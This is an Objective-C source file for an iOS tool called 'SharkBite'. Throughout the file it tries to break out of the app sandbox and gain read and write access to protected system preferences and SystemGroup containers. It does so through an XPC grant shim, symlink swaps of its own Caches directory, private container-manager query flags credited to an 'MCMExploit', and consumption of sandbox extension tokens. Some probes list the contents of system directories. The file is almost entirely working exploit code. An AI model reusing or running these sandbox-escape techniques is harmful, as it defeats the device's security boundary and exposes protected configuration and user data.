#import "SharkBite.h"
#import "Hotd0gShim.h"
#import "worse_query.h"

#import <Foundation/Foundation.h>
#import <CoreFoundation/CoreFoundation.h>
#import <dlfcn.h>
#import <xpc/xpc.h>
#include <errno.h>
#include <fcntl.h>
#include <sys/stat.h>
#include <dirent.h>
#include <unistd.h>
#import <os/log.h>

static void SBLog(NSString *fmt, ...) {
    va_list ap; va_start(ap, fmt);
    NSString *line = [[NSString alloc] initWithFormat:fmt arguments:ap];
    va_end(ap);
    os_log_with_type(OS_LOG_DEFAULT, OS_LOG_TYPE_DEFAULT, "[SharkBite] %{public}@", line);
}

static BOOL SBCanOpenDir(NSString *path, int *outErrno) {
    int fd = open(path.fileSystemRepresentation, O_RDONLY | O_DIRECTORY);
    if (fd >= 0) { close(fd); return YES; }
    if (outErrno) *outErrno = errno;
    return NO;
}

static NSString *SBErrString(NSString *path) {
    int e = 0;
    if (SBCanOpenDir(path, &e)) return @"open=OK";
    return [NSString stringWithFormat:@"open=ERR(%d %s)", e, strerror(e)];
}

static NSArray<NSString *> *SBParentCandidates(NSString *targetDir) {
    if ([targetDir hasPrefix:@"/private/var/mobile/Library"]) {
        return @[@"/private/var/mobile/Library", @"/private/var/mobile", @"/private/var"];
    }
    if ([targetDir hasPrefix:@"/private/var/Managed Preferences"]) {
        return @[@"/private/var/mobile", @"/private/var"];
    }
    NSMutableArray *out = [NSMutableArray array];
    NSString *cur = [targetDir stringByDeletingLastPathComponent];
    for (int i = 0; i < 3 && cur.length > 1; i++) {
        [out addObject:cur];
        cur = [cur stringByDeletingLastPathComponent];
    }
    return out;
}

BOOL sharkbiteTryParentGrant(NSString *targetDir, NSString **outMethod) {
    NSDictionary *conn = hd_connect();
    if (![conn[@"ok"] boolValue]) {
        SBLog(@"parent grant: connect failed: %@", conn[@"detail"] ?: conn[@"error"] ?: @"?");
        return NO;
    }
    for (NSString *parent in SBParentCandidates(targetDir)) {
        NSDictionary *r = hd_photos_grant(parent) ?: @{};
        BOOL ok = [r[@"ok"] boolValue];
        int e = 0;
        BOOL dirOpen = SBCanOpenDir(targetDir, &e);
        BOOL writable = access(targetDir.fileSystemRepresentation, W_OK) == 0;
        SBLog(@"parent grant %@ -> ok=%d token=%@ | target %@ dirOpen=%d(err=%d) W_OK=%d",
              parent, ok, r[@"tokenClass"] ?: @"none", targetDir, dirOpen, e, writable);
        if (ok && (dirOpen || writable)) {
            if (outMethod) *outMethod = [@"hotd0g/parent:" stringByAppendingString:parent];
            return YES;
        }
    }
    return NO;
}

NSDictionary *sharkbiteProbeParentGrants(void) {
    NSMutableArray<NSString *> *lines = [NSMutableArray array];
    NSDictionary *conn = hd_connect() ?: @{};
    BOOL connected = [conn[@"ok"] boolValue];
    [lines addObject:[NSString stringWithFormat:@"XPC connect: %@ (%@)",
                      connected ? @"OK" : @"FAIL", conn[@"error"] ?: conn[@"control"] ?: @"?"]];
    SBLog(@"probe start: XPC %@ detail=%@", connected ? @"OK" : @"FAIL", conn[@"detail"] ?: @"");

    NSString *targetDir = @"/private/var/mobile/Library/Preferences";
    NSString *targetFile = [targetDir stringByAppendingPathComponent:@"com.apple.UIKit.plist"];
    BOOL anyAccess = NO;

    NSArray<NSString *> *roots = @[@"/private/var/mobile/Library", @"/private/var/mobile", @"/private/var"];
    for (NSString *root in roots) {
        NSDictionary *r = hd_photos_grant(root) ?: @{};
        BOOL ok = [r[@"ok"] boolValue];
        NSString *err = r[@"error"] ?: r[@"detail"] ?: r[@"state"] ?: @"";
        int e = 0;
        BOOL dirOpen = SBCanOpenDir(targetDir, &e);
        BOOL rOK = access(targetFile.fileSystemRepresentation, R_OK) == 0;
        BOOL wOK = access(targetFile.fileSystemRepresentation, W_OK) == 0;
        if (dirOpen || rOK || wOK) anyAccess = YES;
        NSString *line = [NSString stringWithFormat:@"root %@: ok=%@ token=%@ resolved=%@ | Prefs open=%d(%d) fileR=%d fileW=%d %@",
                          root, ok ? @"YES" : @"NO", r[@"tokenClass"] ?: @"none",
                          r[@"standardizedResolvedPath"] ?: @"?",
                          dirOpen, e, rOK, wOK, ok ? @"" : [NSString stringWithFormat:@"err=%@", err]];
        [lines addObject:line];
        SBLog(@"%@", line);
    }
    // Also try opening the target directory and listing a few entries as a direct test.
    int e = 0;
    BOOL dirOpen = SBCanOpenDir(targetDir, &e);
    [lines addObject:[NSString stringWithFormat:@"Preferences dir: %@", dirOpen ? @"OPEN" : [NSString stringWithFormat:@"DENIED (errno %d)", e]]];
    SBLog(@"probe result: anyAccess=%d %@", anyAccess, dirOpen ? @"dirOpen" : @"dirDenied");
    return @{ @"ok": @(anyAccess), @"lines": lines };
}

// MARK: - MCM flag/part variants

typedef void *(*SBQueryCreate)(void);
typedef void (*SBQuerySetClass)(void *, uint64_t);
typedef void (*SBQuerySetGroups)(void *, xpc_object_t);
typedef void (*SBQuerySetFlags)(void *, uint64_t);
typedef void (*SBQuerySetPart)(void *, uint64_t);
typedef void *(*SBQueryGetResult)(void *);
typedef void (*SBQueryFree)(void *);
typedef char *(*SBCopyToken)(void *);
typedef int64_t (*SBConsume)(const char *);
typedef int (*SBRelease)(int64_t);

static NSString *SBResolvedGroup(void) {
    NSString *raw = worse_query_get_app_group();
    if (raw.length) {
        return [raw containsString:@"/"] ? (raw.lastPathComponent ?: @"group.io.kitik.worsequery") : raw;
    }
    return @"group.io.kitik.worsequery";
}


static void *SBGetResultBounded(SBQueryGetResult fn, void *q, int seconds, BOOL *blocked) {
    __block void *res = NULL;
    dispatch_semaphore_t sem = dispatch_semaphore_create(0);
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        res = fn(q);
        dispatch_semaphore_signal(sem);
    });
    if (dispatch_semaphore_wait(sem, dispatch_time(DISPATCH_TIME_NOW, (int64_t)seconds * NSEC_PER_SEC)) != 0) {
        if (blocked) *blocked = YES;
        return NULL;
    }
    return res;
}

NSDictionary *sharkbiteProbeMCMVariants(void) {
    NSMutableArray<NSString *> *lines = [NSMutableArray array];
    NSString *group = SBResolvedGroup();
    NSString *targetDir = @"/private/var/mobile/Library/Preferences";
    [lines addObject:[NSString stringWithFormat:@"group: %@", group]];
    SBLog(@"MCM probe start group=%@ target=%@", group, targetDir);

    NSURL *groupRoot = [NSFileManager.defaultManager containerURLForSecurityApplicationGroupIdentifier:group];
    if (!groupRoot) {
        [lines addObject:@"app group container not accessible"];
        SBLog(@"MCM probe: no app group container URL");
        return @{ @"ok": @NO, @"lines": lines };
    }
    NSString *caches = [[groupRoot.path stringByAppendingPathComponent:@"Library"] stringByAppendingPathComponent:@"Caches"];
    NSString *backup = [caches stringByAppendingFormat:@".sharkbite-backup-%d", getpid()];
    NSFileManager *fm = NSFileManager.defaultManager;

    void *mgr = dlopen("/usr/lib/system/libsystem_containermanager.dylib", RTLD_NOW | RTLD_LOCAL);
    if (!mgr) {
        [lines addObject:@"libsystem_containermanager unavailable"];
        return @{ @"ok": @NO, @"lines": lines };
    }
    SBQueryCreate qCreate = (SBQueryCreate)dlsym(mgr, "container_query_create");
    SBQuerySetClass qSetClass = (SBQuerySetClass)dlsym(mgr, "container_query_set_class");
    SBQuerySetGroups qSetGroups = (SBQuerySetGroups)dlsym(mgr, "container_query_set_group_identifiers");
    SBQuerySetFlags qSetFlags = (SBQuerySetFlags)dlsym(mgr, "container_query_operation_set_flags");
    SBQuerySetPart qSetPart = (SBQuerySetPart)dlsym(mgr, "container_query_operation_set_part");
    SBQueryGetResult qGetResult = (SBQueryGetResult)dlsym(mgr, "container_query_get_single_result");
    SBQueryFree qFree = (SBQueryFree)dlsym(mgr, "container_query_free");
    SBCopyToken qCopyToken = (SBCopyToken)dlsym(mgr, "container_copy_sandbox_token");
    SBConsume sConsume = (SBConsume)dlsym(RTLD_DEFAULT, "sandbox_extension_consume");
    SBRelease sRelease = (SBRelease)dlsym(RTLD_DEFAULT, "sandbox_extension_release");
    if (!qCreate || !qSetClass || !qSetGroups || !qSetFlags || !qSetPart || !qGetResult ||
        !qFree || !qCopyToken || !sConsume) {
        [lines addObject:@"container manager symbols missing"];
        dlclose(mgr);
        return @{ @"ok": @NO, @"lines": lines };
    }

    // Swap Caches -> target directory while probing; restore at the end.
    struct stat st;
    BOOL hadCaches = lstat(caches.fileSystemRepresentation, &st) == 0;
    if (hadCaches && !(st.st_mode & S_IFLNK)) {
        [fm removeItemAtPath:backup error:NULL];
        if (![fm moveItemAtPath:caches toPath:backup error:NULL]) {
            [lines addObject:@"could not move Library/Caches aside"];
            dlclose(mgr);
            return @{ @"ok": @NO, @"lines": lines };
        }
    } else if (hadCaches) {
        unlink(caches.fileSystemRepresentation);
    }
    [fm createDirectoryAtPath:[caches stringByDeletingLastPathComponent] withIntermediateDirectories:YES attributes:nil error:NULL];
    BOOL linked = symlink(targetDir.fileSystemRepresentation, caches.fileSystemRepresentation) == 0;
    if (!linked) {
        [lines addObject:[NSString stringWithFormat:@"symlink failed errno=%d", errno]];
        if (hadCaches) [fm moveItemAtPath:backup toPath:caches error:NULL];
        dlclose(mgr);
        return @{ @"ok": @NO, @"lines": lines };
    }

    // Start with the known-safe combination (part 3, same flags worse_query
    // uses), then try MCMExploit's flag and other flag variants. Every query
    // is bounded; if one blocks we stop immediately and restore Caches.
    NSArray<NSNumber *> *parts = @[@3];
    NSArray<NSNumber *> *flags = @[
        @0x0000008000000000ULL, // worse_query default
        @0x0000008100000000ULL, // Samae MCMExploit
        @0x0000000800000000ULL, // worse_query alt
        @0x00000080000000000ULL,
        @0x0000000000000000ULL,
    ];
    int successCount = 0;
    int tokenNullCount = 0;
    int noResultCount = 0;
    BOOL stop = NO;
    for (NSNumber *partN in parts) {
        if (stop) break;
        for (NSNumber *flagN in flags) {
            if (stop) break;
            uint64_t part = partN.unsignedLongLongValue;
            uint64_t flag = flagN.unsignedLongLongValue;
            SBLog(@"MCM try part=%llu flags=0x%llx", part, flag);
            void *q = qCreate();
            if (!q) {
                SBLog(@"MCM qCreate returned NULL");
                continue;
            }
            qSetClass(q, 7);
            xpc_object_t ident = xpc_string_create(group.UTF8String);
            if (!ident) {
                SBLog(@"MCM xpc_string_create returned NULL");
                qFree(q);
                continue;
            }
            qSetGroups(q, ident);
            qSetPart(q, part);
            qSetFlags(q, flag);
            SBLog(@"MCM query set up, calling get_single_result");
            BOOL blocked = NO;
            void *res = SBGetResultBounded(qGetResult, q, 2, &blocked);
            if (blocked) {
                NSString *line = [NSString stringWithFormat:@"part=%llu flags=0x%llx -> BLOCKED >2s (stopped)", part, flag];
                [lines addObject:line];
                SBLog(@"MCM %@", line);
                stop = YES;
                break;
            }
            SBLog(@"MCM get_single_result -> %s", res ? "result" : "NULL");
            BOOL gotToken = NO;
            BOOL accessOK = NO;
            if (res) {
                char *tok = qCopyToken(res);
                SBLog(@"MCM copy_sandbox_token -> %s", tok ? "token" : "NULL");
                if (tok) {
                    int64_t handle = sConsume(tok);
                    free(tok);
                    SBLog(@"MCM consume -> %lld", (long long)handle);
                    if (handle >= 0) {
                        gotToken = YES;
                        int e = 0;
                        accessOK = SBCanOpenDir(targetDir, &e);
                        SBLog(@"MCM access target dir -> %d errno=%d", accessOK, e);
                        if (accessOK) successCount++;
                        if (sRelease) sRelease(handle);
                    }
                } else {
                    tokenNullCount++;
                }
            } else {
                noResultCount++;
            }
            if (gotToken || accessOK) {
                NSString *line = [NSString stringWithFormat:@"part=%llu flags=0x%llx -> token=%@ access=%d",
                                  part, flag, gotToken ? @"YES" : @"NO", accessOK];
                [lines addObject:line];
                SBLog(@"MCM %@", line);
            }
            qFree(q);
        }
    }

    // restore Caches
    SBLog(@"MCM probe restoring Caches");
    unlink(caches.fileSystemRepresentation);
    if (hadCaches) [fm moveItemAtPath:backup toPath:caches error:NULL];
    else [fm createDirectoryAtPath:caches withIntermediateDirectories:NO attributes:nil error:NULL];

    NSString *summary = [NSString stringWithFormat:@"done: success=%d tokenNull=%d noResult=%d", successCount, tokenNullCount, noResultCount];
    [lines addObject:summary];
    SBLog(@"MCM probe %@", summary);
    dlclose(mgr);
    return @{ @"ok": @(successCount > 0), @"lines": lines };
}


// MARK: - direct CFPreferences access

NSDictionary *sharkbiteProbeDirectPrefs(void) {
    NSMutableArray<NSString *> *lines = [NSMutableArray array];
    NSString *domain = @"com.apple.UIKit";
    NSString *key = @"UIAnimationDragCoefficient";
    NSString *file = @"/private/var/mobile/Library/Preferences/com.apple.UIKit.plist";

    // current effective value (merges managed profile + user prefs)
    CFTypeRef cur = CFPreferencesCopyAppValue((__bridge CFStringRef)key, (__bridge CFStringRef)domain);
    NSString *curDesc = @"(nil)";
    if (cur) {
        if (CFGetTypeID(cur) == CFNumberGetTypeID()) curDesc = [NSString stringWithFormat:@"%.3f", [(__bridge NSNumber *)cur doubleValue]];
        else curDesc = [(__bridge id)cur description];
        CFRelease(cur);
    }
    [lines addObject:[NSString stringWithFormat:@"effective %@ = %@", key, curDesc]];
    SBLog(@"prefs effective %@ = %@", key, curDesc);

    int e = 0;
    BOOL dirOpen = SBCanOpenDir([file stringByDeletingLastPathComponent], &e);
    struct stat st;
    BOOL fileStat = lstat(file.fileSystemRepresentation, &st) == 0;
    NSData *direct = [NSData dataWithContentsOfFile:file];
    NSString *fileLine = [NSString stringWithFormat:@"direct: Preferences %@, file stat=%d read=%luB R=%d W=%d",
                          dirOpen ? @"OPEN" : [NSString stringWithFormat:@"DENIED(errno %d)", e],
                          fileStat, (unsigned long)direct.length,
                          access(file.fileSystemRepresentation, R_OK) == 0,
                          access(file.fileSystemRepresentation, W_OK) == 0];
    [lines addObject:fileLine];
    SBLog(@"%@", fileLine);

    // Test writing a harmless probe key through cfprefsd.
    NSString *probeKey = @"SharkBiteProbe";
    CFPreferencesSetValue((__bridge CFStringRef)probeKey, kCFBooleanTrue,
                          (__bridge CFStringRef)domain, kCFPreferencesCurrentUser, kCFPreferencesAnyHost);
    BOOL sync = CFPreferencesSynchronize((__bridge CFStringRef)domain, kCFPreferencesCurrentUser, kCFPreferencesAnyHost);
    CFTypeRef back = CFPreferencesCopyAppValue((__bridge CFStringRef)probeKey, (__bridge CFStringRef)domain);
    BOOL writeOK = back != NULL;
    if (back) CFRelease(back);
    // remove probe key
    CFPreferencesSetValue((__bridge CFStringRef)probeKey, NULL,
                          (__bridge CFStringRef)domain, kCFPreferencesCurrentUser, kCFPreferencesAnyHost);
    CFPreferencesSynchronize((__bridge CFStringRef)domain, kCFPreferencesCurrentUser, kCFPreferencesAnyHost);
    NSString *cfLine = [NSString stringWithFormat:@"CFPreferences write %@: sync=%d readback=%d", domain, sync, writeOK];
    [lines addObject:cfLine];
    SBLog(@"%@", cfLine);

    // NSUserDefaults suite variant
    NSUserDefaults *ud = [[NSUserDefaults alloc] initWithSuiteName:domain];
    [ud setBool:YES forKey:probeKey];
    BOOL udSync = [ud synchronize];
    BOOL udBack = [ud boolForKey:probeKey];
    [ud removeObjectForKey:probeKey];
    [ud synchronize];
    NSString *udLine = [NSString stringWithFormat:@"NSUserDefaults suite write: sync=%d readback=%d", udSync, udBack];
    [lines addObject:udLine];
    SBLog(@"%@", udLine);

    return @{ @"ok": @(writeOK || udBack), @"lines": lines };
}

// MARK: - symlink traversal

static NSString *SBSymlinkPath(NSString *targetDir) {
    NSArray<NSString *> *docs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES);
    if (!docs.count) return nil;
    return [docs.firstObject stringByAppendingPathComponent:@"SharkBitePrefsLink"];
}

BOOL sharkbiteTrySymlinkGrant(NSString *targetDir, NSString **outMethod) {
    NSString *link = SBSymlinkPath(targetDir);
    if (!link.length) return NO;
    NSFileManager *fm = NSFileManager.defaultManager;
    struct stat st;
    if (lstat(link.fileSystemRepresentation, &st) == 0) {
        if (S_ISLNK(st.st_mode)) unlink(link.fileSystemRepresentation);
        else [fm removeItemAtPath:link error:NULL];
    }
    if (symlink(targetDir.fileSystemRepresentation, link.fileSystemRepresentation) != 0) {
        SBLog(@"symlink grant: symlink failed errno=%d", errno);
        return NO;
    }
    NSDictionary *r = hd_photos_grant(link) ?: @{};
    BOOL ok = [r[@"ok"] boolValue];
    int e = 0;
    BOOL dirOpen = SBCanOpenDir(targetDir, &e);
    BOOL wOK = access(targetDir.fileSystemRepresentation, W_OK) == 0;
    SBLog(@"symlink grant %@ -> ok=%d token=%@ | target %@ open=%d(err=%d) W_OK=%d err=%@",
          link, ok, r[@"tokenClass"] ?: @"none", targetDir, dirOpen, e, wOK, r[@"error"] ?: @"");
    if (ok && (dirOpen || wOK)) {
        if (outMethod) *outMethod = @"hotd0g/symlink";
        return YES;
    }
    return NO;
}

NSDictionary *sharkbiteProbeSymlink(void) {
    NSMutableArray<NSString *> *lines = [NSMutableArray array];
    NSString *targetDir = @"/private/var/mobile/Library/Preferences";
    NSString *targetFile = [targetDir stringByAppendingPathComponent:@"com.apple.UIKit.plist"];
    NSString *docs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES).firstObject ?: @"?";
    [lines addObject:[NSString stringWithFormat:@"home: %@", NSHomeDirectory()]];
    [lines addObject:[NSString stringWithFormat:@"docs: %@", docs]];
    SBLog(@"symlink probe home=%@ docs=%@", NSHomeDirectory(), docs);

    NSArray<NSString *> *dirs = @[@"/private/var/mobile/Library/Preferences",
                                  @"/private/var/mobile/Library",
                                  @"/private/var/mobile",
                                  @"/private/var"];
    for (NSString *dir in dirs) {
        BOOL ok = sharkbiteTrySymlinkGrant(dir, NULL);
        int e = 0;
        BOOL open = SBCanOpenDir(dir, &e);
        BOOL r = access(targetFile.fileSystemRepresentation, R_OK) == 0;
        BOOL w = access(targetFile.fileSystemRepresentation, W_OK) == 0;
        NSString *line = [NSString stringWithFormat:@"link->%@: granted=%d | open=%d(%d) fileR=%d fileW=%d", dir, ok, open, e, r, w];
        [lines addObject:line];
        SBLog(@"%@", line);
        if (open || r || w) break;
    }
    // Also symlink directly to the plist file and try to grant it.
    NSString *linkFile = [docs stringByAppendingPathComponent:@"SharkBiteUKitLink.plist"];
    unlink(linkFile.fileSystemRepresentation);
    if (symlink(targetFile.fileSystemRepresentation, linkFile.fileSystemRepresentation) == 0) {
        NSDictionary *r = hd_photos_grant(linkFile) ?: @{};
        NSData *d = [NSData dataWithContentsOfFile:targetFile];
        BOOL canRead = d.length > 0;
        BOOL canWrite = access(targetFile.fileSystemRepresentation, W_OK) == 0;
        NSString *line = [NSString stringWithFormat:@"file symlink grant: ok=%d token=%@ read=%luB W=%d err=%@",
                          [r[@"ok"] boolValue], r[@"tokenClass"] ?: @"none",
                          (unsigned long)d.length, canWrite, r[@"error"] ?: @""];
        [lines addObject:line];
        SBLog(@"%@", line);
    } else {
        [lines addObject:[NSString stringWithFormat:@"file symlink failed errno=%d", errno]];
    }
    BOOL any = (access(targetDir.fileSystemRepresentation, W_OK) == 0) ||
               (access(targetFile.fileSystemRepresentation, W_OK) == 0);
    return @{ @"ok": @(any), @"lines": lines };
}

// MARK: - LocalStorage fid parent grants

NSDictionary *sharkbiteProbeFIDParent(void) {
    NSMutableArray<NSString *> *lines = [NSMutableArray array];
    NSDictionary *conn = hd_connect() ?: @{};
    if (![conn[@"ok"] boolValue]) {
        [lines addObject:@"XPC connect failed"];
        return @{ @"ok": @NO, @"lines": lines };
    }
    NSString *targetDir = @"/private/var/mobile/Library/Preferences";
    NSString *targetFile = [targetDir stringByAppendingPathComponent:@"com.apple.UIKit.plist"];
    NSArray<NSString *> *paths = @[@"/private/var/mobile/Library",
                                   @"/private/var/mobile",
                                   @"/private/var/mobile/Library/Preferences"];
    for (NSString *p in paths) {
        SBLog(@"FID grant try %@", p);
        NSDictionary *r = hd_fid_grant(p) ?: @{};
        BOOL ok = [r[@"ok"] boolValue];
        int e = 0;
        BOOL open = SBCanOpenDir(targetDir, &e);
        BOOL w = access(targetFile.fileSystemRepresentation, W_OK) == 0;
        BOOL rd = access(targetFile.fileSystemRepresentation, R_OK) == 0;
        NSString *line = [NSString stringWithFormat:@"fid %@: ok=%@ err=%@ | Prefs open=%d(%d) R=%d W=%d",
                          p, ok ? @"YES" : @"NO", r[@"error"] ?: r[@"detail"] ?: @"",
                          open, e, rd, w];
        [lines addObject:line];
        SBLog(@"%@", line);
        if (open || w) return @{ @"ok": @YES, @"lines": lines };
    }
    return @{ @"ok": @NO, @"lines": lines };
}


// MARK: - SystemGroup containers via worse_query

NSDictionary *sharkbiteProbeSystemGroups(void) {
    NSMutableArray<NSString *> *lines = [NSMutableArray array];
    NSString *group = SBResolvedGroup();
    NSInteger major = NSProcessInfo.processInfo.operatingSystemVersion.majorVersion;
    BOOL altFlags = (major == 26); // targets are not AppGroup paths; on 27 this is false
    NSString *baseA = @"/private/var/containers/Shared/SystemGroup";
    NSString *baseB = @"/private/var/mobile/Containers/Shared/SystemGroup";
    NSArray<NSString *> *subpaths = @[
        @"",
        @"systemgroup.com.apple.mobilegestaltcache/Library/Caches",
        @"systemgroup.com.apple.installcoordinationd/Library/InstallCoordination",
        @"systemgroup.com.apple.configurationprofiles",
        @"systemgroup.com.apple.configurationprofiles/Library/ConfigurationProfiles",
        @"systemgroup.com.apple.osanalytics/DiagnosticReports",
        @"systemgroup.com.apple.pisco.suinfo",
        @"systemgroup.com.apple.lsd.iconscache",
        @"systemgroup.com.apple.nsurlstoragedresources",
        @"systemgroup.com.apple.ondemandresources",
        @"systemgroup.com.apple.codecoveragedata",
    ];
    SBLog(@"SystemGroup probe start group=%@ major=%ld", group, (long)major);
    [lines addObject:[NSString stringWithFormat:@"group: %@", group]];

    int successCount = 0;
    for (NSString *base in @[baseA, baseB]) {
        for (NSString *sub in subpaths) {
            NSString *target = sub.length ? [base stringByAppendingPathComponent:sub] : base;
            int64_t handle = worse_query(target, group, altFlags, false);
            if (handle <= 0) {
                if (sub.length && handle != -255) {
                    SBLog(@"SystemGroup %@ -> worse_query %lld", target, (long long)handle);
                }
                continue;
            }
            successCount++;
            DIR *d = opendir(target.fileSystemRepresentation);
            int entries = 0;
            NSMutableArray<NSString *> *names = [NSMutableArray array];
            if (d) {
                struct dirent *e;
                while ((e = readdir(d))) {
                    if (!strcmp(e->d_name, ".") || !strcmp(e->d_name, "..")) continue;
                    entries++;
                    if (names.count < 8) [names addObject:@(e->d_name)];
                }
                closedir(d);
            }
            BOOL w = access(target.fileSystemRepresentation, W_OK) == 0;
            NSString *line = [NSString stringWithFormat:@"OK %@ | entries=%d W=%d%@%@",
                              target, entries, w,
                              names.count ? @" [" : @"",
                              names.count ? [[names componentsJoinedByString:@", "] stringByAppendingString:@"]"] : @""];
            [lines addObject:line];
            SBLog(@"%@", line);
            worse_query_release(handle);
        }
    }
    NSString *summary = [NSString stringWithFormat:@"done: accessible=%d", successCount];
    [lines addObject:summary];
    SBLog(@"SystemGroup probe %@", summary);
    return @{ @"ok": @(successCount > 0), @"lines": lines };
}


// MARK: - Library ancestor token (plain bookmark / fid / symlink)

static BOOL SBSandboxWriteAllowed(NSString *path) {
    typedef int (*sb_check_fn)(pid_t, const char *, int, ...);
    static sb_check_fn check;
    static dispatch_once_t once;
    dispatch_once(&once, ^{ check = (sb_check_fn)dlsym(RTLD_DEFAULT, "sandbox_check"); });
    if (!check) return NO;
    // SANDBOX_FILTER_PATH = 0 (variant), path as string
    return check(getpid(), "file-write-data", 0, path.fileSystemRepresentation) == 0;
}

static BOOL SBTestDirAccess(NSString *targetDir, BOOL *outCanWrite, int *outErrno) {
    int e = 0;
    BOOL isOpen = SBCanOpenDir(targetDir, &e);
    if (outErrno) *outErrno = e;
    BOOL w = access(targetDir.fileSystemRepresentation, W_OK) == 0;
    if (!w) {
        // try creating a harmless probe file to prove write access
        NSString *probe = [targetDir stringByAppendingPathComponent:
                           [NSString stringWithFormat:@".sharkbite_probe_%d", getpid()]];
        int fd = open(probe.fileSystemRepresentation, O_CREAT | O_WRONLY | O_TRUNC, 0644);
        if (fd >= 0) {
            close(fd);
            unlink(probe.fileSystemRepresentation);
            w = YES;
        }
    }
    if (outCanWrite) *outCanWrite = w;
    return isOpen;
}

static NSDictionary *SBTryOneAncestor(NSString *route, NSString *libraryDir) {
    // route is already executed; this just tests the target
    NSString *prefsDir = @"/private/var/mobile/Library/Preferences";
    NSString *prefsFile = [prefsDir stringByAppendingPathComponent:@"com.apple.UIKit.plist"];
    BOOL writeOK = NO; int e = 0;
    BOOL openPrefs = SBTestDirAccess(prefsDir, &writeOK, &e);
    BOOL r = access(prefsFile.fileSystemRepresentation, R_OK) == 0;
    BOOL w = access(prefsFile.fileSystemRepresentation, W_OK) == 0;
    BOOL sb = SBSandboxWriteAllowed(prefsFile);
    NSString *line = [NSString stringWithFormat:@"%@ -> Prefs open=%d(err=%d) dirW=%d fileR=%d fileW=%d sandboxWrite=%d",
                      route, openPrefs, e, writeOK, r, w, sb];
    SBLog(@"%@", line);
    return @{ @"line": line, @"ok": @(writeOK || w || openPrefs) };
}

BOOL sharkbiteTryLibraryAncestorGrant(NSString *targetDir, NSString **outMethod) {
    // targetDir must be under /private/var/mobile/Library; grant the Library root.
    NSString *library = @"/private/var/mobile/Library";
    NSDictionary *conn = hd_connect() ?: @{};
    if (![conn[@"ok"] boolValue]) return NO;

    // 1) plain bookmark of Library
    NSDictionary *plain = hd_grant(library) ?: @{};
    BOOL pOK = [plain[@"ok"] boolValue];
    SBLog(@"library ancestor plain bookmark: ok=%d err=%@", pOK, plain[@"error"] ?: @"");
    if (pOK) {
        BOOL w = NO; int e = 0;
        BOOL open = SBTestDirAccess(targetDir, &w, &e);
        if (open || w) {
            if (outMethod) *outMethod = @"hotd0g/library-plain";
            return YES;
        }
    }

    // 2) LocalStorage fid of Library directory
    NSDictionary *fid = hd_fid_grant(library) ?: @{};
    BOOL fOK = [fid[@"ok"] boolValue];
    SBLog(@"library ancestor fid: ok=%d err=%@", fOK, fid[@"error"] ?: fid[@"detail"] ?: @"");
    if (fOK) {
        BOOL w = NO; int e = 0;
        BOOL open = SBTestDirAccess(targetDir, &w, &e);
        if (open || w) {
            if (outMethod) *outMethod = @"hotd0g/library-fid";
            return YES;
        }
    }

    // 3) symlink inside own container -> Library
    if (sharkbiteTrySymlinkGrant(library, NULL)) {
        BOOL w = NO; int e = 0;
        BOOL open = SBTestDirAccess(targetDir, &w, &e);
        if (open || w) {
            if (outMethod) *outMethod = @"hotd0g/library-symlink";
            return YES;
        }
    }
    return NO;
}

NSDictionary *sharkbiteProbeLibraryAncestor(void) {
    NSMutableArray<NSString *> *lines = [NSMutableArray array];
    NSString *library = @"/private/var/mobile/Library";
    NSDictionary *conn = hd_connect() ?: @{};
    if (![conn[@"ok"] boolValue]) {
        [lines addObject:[NSString stringWithFormat:@"XPC connect failed: %@", conn[@"error"] ?: @"?"]];
        return @{ @"ok": @NO, @"lines": lines };
    }
    [lines addObject:@"XPC: connected"];

    // baseline before any grant
    BOOL w0 = NO; int e0 = 0;
    BOOL open0 = SBTestDirAccess(@"/private/var/mobile/Library/Preferences", &w0, &e0);
    [lines addObject:[NSString stringWithFormat:@"baseline: Prefs open=%d(err=%d) W=%d", open0, e0, w0]];

    // 1) plain bookmark route
    SBLog(@"Library probe: plain bookmark hd_grant(%@)", library);
    NSDictionary *plain = hd_grant(library) ?: @{};
    SBLog(@"Library probe plain: ok=%d stage=%@ error=%@ token=%@", [plain[@"ok"] boolValue],
          plain[@"stage"] ?: @"", plain[@"error"] ?: @"", plain[@"tokenClass"] ?: @"none");
    NSDictionary *r1 = SBTryOneAncestor(@"plain-bookmark(Library)", library);
    [lines addObject:r1[@"line"]];
    if ([r1[@"ok"] boolValue]) return @{ @"ok": @YES, @"lines": lines };

    // 2) LocalStorage fid route
    SBLog(@"Library probe: fid hd_fid_grant(%@)", library);
    NSDictionary *fid = hd_fid_grant(library) ?: @{};
    SBLog(@"Library probe fid: ok=%d err=%@", [fid[@"ok"] boolValue], fid[@"error"] ?: fid[@"detail"] ?: @"");
    NSDictionary *r2 = SBTryOneAncestor(@"fid(Library)", library);
    [lines addObject:r2[@"line"]];
    if ([r2[@"ok"] boolValue]) return @{ @"ok": @YES, @"lines": lines };

    // 3) symlink inside own Documents -> Library
    BOOL sl = sharkbiteTrySymlinkGrant(library, NULL);
    NSDictionary *r3 = SBTryOneAncestor([NSString stringWithFormat:@"symlink(Library) grant=%d", sl], library);
    [lines addObject:r3[@"line"]];
    BOOL any = [r3[@"ok"] boolValue];
    return @{ @"ok": @(any), @"lines": lines };
}
